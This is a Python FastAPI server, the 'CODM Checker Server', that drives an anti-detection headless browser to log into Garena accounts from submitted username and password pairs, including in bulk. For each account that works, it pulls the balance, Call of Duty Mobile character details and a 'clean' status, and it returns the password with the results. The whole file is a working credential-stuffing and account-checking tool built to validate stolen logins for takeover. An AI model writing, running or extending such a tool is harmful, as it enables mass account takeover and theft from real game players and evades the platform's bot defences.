#!/usr/bin/env python3
# pip install fastapi "uvicorn[standard]" cloakbrowser==0.6.5 pydantic playwright
# run: uvicorn codm_server:app --host 0.0.0.0 --port 8000 --workers 1
#
# Free cloakbrowser = 1 concurrent session. Keep POOL_SIZE=1 unless licensed.

from __future__ import annotations

import asyncio
import json
import logging
import os
import re
import time
from contextlib import asynccontextmanager
from typing import Any, Dict, List, Optional

from fastapi import FastAPI, HTTPException
from fastapi.responses import JSONResponse
from pydantic import BaseModel

# ── Config ──────────────────────────────────────────────────────────────
HOST          = os.getenv("HOST", "0.0.0.0")
PORT          = int(os.getenv("PORT", "8000"))
# free cloakbrowser allows 1 concurrent session — default 1
POOL_SIZE     = int(os.getenv("POOL_SIZE", "1"))
HEADLESS      = os.getenv("HEADLESS", "1") == "1"
CHECK_TIMEOUT = int(os.getenv("CHECK_TIMEOUT", "75"))
CLOAK_LICENSE = os.getenv("CLOAKBROWSER_LICENSE_KEY") or None
# suppress incomplete Windows-font warning on Linux
os.environ.setdefault("CLOAKBROWSER_SUPPRESS_FONT_WARNING", "1")

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
)
log = logging.getLogger("codm-server")

# ── Browser backend: async only ─────────────────────────────────────────
_BACKEND = None  # "cloak" | "playwright"
_launch_async = None

try:
    from cloakbrowser import launch_async as _cloak_launch_async
    _launch_async = _cloak_launch_async
    _BACKEND = "cloak"
    log.info("backend: cloakbrowser launch_async")
except Exception as e_cloak:
    log.warning("cloakbrowser launch_async unavailable (%s); trying playwright", e_cloak)
    try:
        from playwright.async_api import async_playwright as _async_playwright

        async def _pw_launch_async(headless: bool = True, **kwargs: Any) -> Any:
            pw = await _async_playwright().start()
            browser = await pw.chromium.launch(
                headless=headless,
                args=[
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-blink-features=AutomationControlled",
                    "--disable-gpu",
                ],
            )
            # attach playwright handle so we can stop it on close
            browser._pw = pw
            return browser

        _launch_async = _pw_launch_async
        _BACKEND = "playwright"
        log.info("backend: playwright async chromium")
    except Exception as e_pw:
        raise SystemExit(
            f"no browser backend available. cloak={e_cloak} playwright={e_pw}"
        ) from e_pw


# ── Browser pool ────────────────────────────────────────────────────────
class BrowserPool:
    """N concurrent browser contexts. Free cloakbrowser → size must be 1."""

    def __init__(self, size: int):
        self.size = max(1, size)
        self._queue: asyncio.Queue = asyncio.Queue()
        self._all: List[Any] = []

    async def start(self) -> None:
        log.info("launching %s browser instance(s) via %s…", self.size, _BACKEND)
        for i in range(self.size):
            browser = await self._launch_one(i)
            self._all.append(browser)
            await self._queue.put(browser)
            log.info("  [%s/%s] ready", i + 1, self.size)

    async def _launch_one(self, idx: int) -> Any:
        kwargs: Dict[str, Any] = {
            "headless": HEADLESS,
        }
        if _BACKEND == "cloak":
            kwargs["args"] = [
                "--no-sandbox",
                "--disable-dev-shm-usage",
                "--disable-blink-features=AutomationControlled",
                "--disable-gpu",
            ]
            if CLOAK_LICENSE:
                kwargs["license_key"] = CLOAK_LICENSE
            # humanize if supported
            try:
                return await _launch_async(**kwargs, humanize=True)
            except TypeError:
                return await _launch_async(**kwargs)
        # playwright path
        return await _launch_async(headless=HEADLESS)

    async def acquire(self) -> Any:
        return await self._queue.get()

    async def release(self, browser: Any) -> None:
        await self._queue.put(browser)

    async def stop(self) -> None:
        for browser in self._all:
            try:
                close = getattr(browser, "close", None)
                if close:
                    result = close()
                    if asyncio.iscoroutine(result):
                        await result
                pw = getattr(browser, "_pw", None)
                if pw is not None:
                    stop = getattr(pw, "stop", None)
                    if stop:
                        result = stop()
                        if asyncio.iscoroutine(result):
                            await result
            except Exception:
                pass
        self._all.clear()


# ── Check helpers ───────────────────────────────────────────────────────
async def _maybe_await(x: Any) -> Any:
    if asyncio.iscoroutine(x):
        return await x
    return x


async def _fetch_json(page: Any, url: str) -> Optional[Any]:
    js = (
        "(async () => { try {"
        f"  const r = await fetch({json.dumps(url)}, {{credentials: 'include'}});"
        "  if (!r.ok) return {__status: r.status};"
        "  return await r.json();"
        "} catch (e) { return {__error: String(e)}; } })()"
    )
    try:
        result = page.evaluate(js)
        if asyncio.iscoroutine(result):
            result = await result
        return result
    except Exception as exc:
        log.debug("fetch %s failed: %s", url, exc)
        return None


async def _fill_first(page: Any, selectors: List[str], value: str) -> bool:
    for sel in selectors:
        try:
            result = page.fill(sel, value, timeout=4000)
            if asyncio.iscoroutine(result):
                await result
            return True
        except Exception:
            continue
    return False


async def _click_first(page: Any, selectors: List[str]) -> bool:
    for sel in selectors:
        try:
            result = page.click(sel, timeout=4000)
            if asyncio.iscoroutine(result):
                await result
            return True
        except Exception:
            continue
    return False


def _mask_email(email: str) -> str:
    if not email or "@" not in email:
        return email
    local, _, domain = email.partition("@")
    if len(local) <= 2:
        return f"{local[0]}***@{domain}"
    return f"{local[0]}{'*' * (len(local) - 2)}{local[-1]}@{domain}"


def _mask_phone(phone: str) -> str:
    digits = re.sub(r"\D", "", phone)
    if len(digits) < 6:
        return phone
    return f"+{digits[:-6]}{'*' * 4}{digits[-2:]}"


# ── Main check routine ──────────────────────────────────────────────────
async def do_check(browser: Any, account: str, password: str) -> Dict[str, Any]:
    result: Dict[str, Any] = {
        "ok": False, "account": account, "password": password,
        "uid": None, "username": None, "country": None,
        "email_display": None, "formatted_mobile": None,
        "shell_balance": 0, "has_codm": False, "is_clean": False,
        "codm_uid": None, "codm_nickname": None, "codm_level": 0,
        "codm_region": None, "error": None, "elapsed_ms": 0,
    }
    t0 = time.time()
    page = None
    try:
        # cloakbrowser.launch_async / playwright: Browser or BrowserContext
        new_page = getattr(browser, "new_page", None)
        if new_page is None:
            # Browser object → open a context first
            ctx = await _maybe_await(browser.new_context())
            page = await _maybe_await(ctx.new_page())
            page._owner_ctx = ctx
        else:
            page = await _maybe_await(browser.new_page())

        await _maybe_await(page.set_default_timeout(30000))
        await _maybe_await(page.set_default_navigation_timeout(45000))

        # 1) login page
        await _maybe_await(page.goto(
            "https://sso.garena.com/universal/login"
            "?app_id=10100&redirect_uri=https%3A%2F%2Faccount.garena.com%2F&locale=en",
            wait_until="domcontentloaded",
        ))
        await asyncio.sleep(1.5)

        # 2) account field
        ok = await _fill_first(page, [
            'input[name="account"]', "#account", 'input[type="text"]',
        ], account)
        if not ok:
            result["error"] = "account field not found"
            return result

        # 3) next
        await asyncio.sleep(0.4)
        clicked = await _click_first(page, [
            'button[type="submit"]', "button:has-text('Next')",
            'button:has-text("Continue")', ".btn-login",
        ])
        if not clicked:
            await _maybe_await(page.press('input[name="account"], #account', "Enter"))

        # 4) password field
        try:
            await _maybe_await(page.wait_for_selector('input[type="password"]', timeout=15000))
        except Exception:
            err = await _maybe_await(page.query_selector('.error, [class*="error"], [class*="alert"]'))
            text = (await _maybe_await(err.inner_text())).strip() if err else ""
            result["error"] = f"account rejected: {text[:120] or 'unknown'}"
            return result

        # 5) password + submit
        await asyncio.sleep(0.4)
        await _fill_first(page, [
            'input[type="password"][name="password"]',
            'input[name="password"]', 'input[type="password"]',
        ], password)
        await asyncio.sleep(0.3)
        clicked = await _click_first(page, [
            'button[type="submit"]', "button:has-text('Log In')", "button:has-text('Login')",
        ])
        if not clicked:
            await _maybe_await(page.press('input[type="password"]', "Enter"))

        # 6) wait for redirect
        try:
            await _maybe_await(page.wait_for_url(
                lambda u: "account.garena.com" in u and "sso.garena.com" not in u,
                timeout=30000,
            ))
        except Exception:
            two_fa = await _maybe_await(page.query_selector(
                'input[name="otp"], input[name="code"], [class*="two-factor"], [class*="2fa"]'
            ))
            if two_fa:
                result["error"] = "2FA required"
                return result
            err = await _maybe_await(page.query_selector('.error, [class*="error"], [class*="alert"]'))
            if err:
                text = (await _maybe_await(err.inner_text())).strip()
                result["error"] = f"login failed: {text[:120]}"
                return result
            result["error"] = "login timeout"
            return result

        await asyncio.sleep(1.8)

        # 7) account info
        acc = await _fetch_json(page, "https://account.garena.com/api/account/get")
        if not isinstance(acc, dict) or "__error" in acc or "__status" in acc:
            result["error"] = "account api blocked"
            return result
        if "uid" not in acc and isinstance(acc.get("data"), dict):
            acc = acc["data"]

        result["uid"] = str(acc.get("uid") or acc.get("user_id") or acc.get("id") or "") or None
        result["username"] = acc.get("username") or acc.get("nickname") or acc.get("name")
        result["country"] = acc.get("country") or acc.get("country_code")
        email = acc.get("email") or ""
        mobile = acc.get("mobile") or acc.get("phone") or ""
        result["email_display"] = _mask_email(email) if email else None
        result["formatted_mobile"] = _mask_phone(mobile) if mobile else None
        try:
            result["shell_balance"] = int(
                acc.get("shell") or acc.get("shell_balance") or acc.get("garena_shell") or 0
            )
        except Exception:
            result["shell_balance"] = 0

        # 8) game bindings
        games = await _fetch_json(page, "https://account.garena.com/api/account/get_game_bind_list")
        game_list: List[Any] = []
        if isinstance(games, dict):
            game_list = (
                games.get("game_list") or games.get("games")
                or games.get("data") or games.get("list") or []
            )
        elif isinstance(games, list):
            game_list = games

        has_codm = False
        for g in game_list:
            if not isinstance(g, dict):
                continue
            name = str(g.get("game_name") or g.get("name") or "").upper()
            app_id = str(g.get("app_id") or g.get("appid") or g.get("id") or "")
            if "CODM" in name or "CALL OF DUTY" in name or app_id == "10100":
                has_codm = True
                result["codm_uid"] = str(
                    g.get("uid") or g.get("role_uid") or g.get("game_uid") or ""
                ) or None
                result["codm_nickname"] = g.get("nickname") or g.get("role_name") or g.get("ign")
                try:
                    result["codm_level"] = int(g.get("level") or g.get("role_level") or 0)
                except Exception:
                    result["codm_level"] = 0
                result["codm_region"] = g.get("region") or g.get("server") or result["country"]
                break
        result["has_codm"] = has_codm

        # 9) CODM enrich
        if has_codm:
            try:
                await _maybe_await(page.goto("https://codm.garena.com/", wait_until="domcontentloaded"))
                await asyncio.sleep(1.2)
                lvl_el = await _maybe_await(page.query_selector('[class*="level"], [data-testid*="level"]'))
                nick_el = await _maybe_await(page.query_selector(
                    '[class*="nickname"], [class*="player-name"], [class*="ign"]'
                ))
                if lvl_el and result["codm_level"] == 0:
                    txt = (await _maybe_await(lvl_el.inner_text()) or "").strip()
                    m = re.search(r"\d+", txt)
                    if m:
                        result["codm_level"] = int(m.group(0))
                if nick_el and not result["codm_nickname"]:
                    result["codm_nickname"] = (await _maybe_await(nick_el.inner_text()) or "").strip() or None
            except Exception:
                pass

        # 10) clean status
        security = await _fetch_json(page, "https://account.garena.com/api/account/get_security_status")
        if isinstance(security, dict) and "__error" not in security:
            banned = bool(security.get("is_banned") or security.get("banned"))
            has_email = bool(security.get("email_bound") or security.get("has_email"))
            has_mobile = bool(security.get("mobile_bound") or security.get("has_mobile"))
            has_2fa = bool(security.get("has_2fa") or security.get("twofa_enabled"))
            result["is_clean"] = (not banned) and (has_email or has_mobile or has_2fa)
        else:
            result["is_clean"] = has_codm and bool(result["email_display"] or result["formatted_mobile"])

        result["ok"] = True
        return result

    except Exception as exc:
        result["error"] = f"{type(exc).__name__}: {str(exc)[:120]}"
        return result
    finally:
        result["elapsed_ms"] = int((time.time() - t0) * 1000)
        if page is not None:
            try:
                ctx = getattr(page, "_owner_ctx", None)
                r = page.close()
                if asyncio.iscoroutine(r):
                    await r
                if ctx is not None:
                    r = ctx.close()
                    if asyncio.iscoroutine(r):
                        await r
            except Exception:
                pass


# ── Lifespan + app ──────────────────────────────────────────────────────
pool: Optional[BrowserPool] = None
sem: Optional[asyncio.Semaphore] = None
started_at = time.time()


@asynccontextmanager
async def lifespan(app: FastAPI):
    global pool, sem
    pool = BrowserPool(POOL_SIZE)
    await pool.start()
    sem = asyncio.Semaphore(POOL_SIZE)
    log.info("ready. backend=%s pool=%s", _BACKEND, POOL_SIZE)
    yield
    log.info("shutting down…")
    if pool:
        await pool.stop()


app = FastAPI(title="CODM Checker Server", version="1.2.0", lifespan=lifespan)


class CheckRequest(BaseModel):
    account: str
    password: str


@app.get("/health")
async def health() -> Dict[str, Any]:
    return {
        "ok": True,
        "uptime_s": int(time.time() - started_at),
        "backend": _BACKEND,
        "pool_size": POOL_SIZE,
        "queue": pool._queue.qsize() if pool else 0,
    }


async def _run_one(req: CheckRequest) -> Dict[str, Any]:
    if not pool or not sem:
        raise HTTPException(503, "server not ready")
    async with sem:
        browser = await pool.acquire()
        try:
            return await asyncio.wait_for(
                do_check(browser, req.account, req.password),
                timeout=CHECK_TIMEOUT,
            )
        except asyncio.TimeoutError:
            return {
                "ok": False, "account": req.account, "password": req.password,
                "error": "check timeout", "elapsed_ms": CHECK_TIMEOUT * 1000,
            }
        finally:
            await pool.release(browser)


@app.post("/check")
async def check(req: CheckRequest) -> JSONResponse:
    if not req.account or not req.password:
        raise HTTPException(400, "account and password required")
    result = await _run_one(req)
    return JSONResponse(result)


@app.post("/bulk")
async def bulk(reqs: List[CheckRequest]) -> JSONResponse:
    results = await asyncio.gather(*(_run_one(r) for r in reqs))
    return JSONResponse({"results": results})


if __name__ == "__main__":
    import uvicorn
    uvicorn.run("codm_server:app", host=HOST, port=PORT, workers=1)
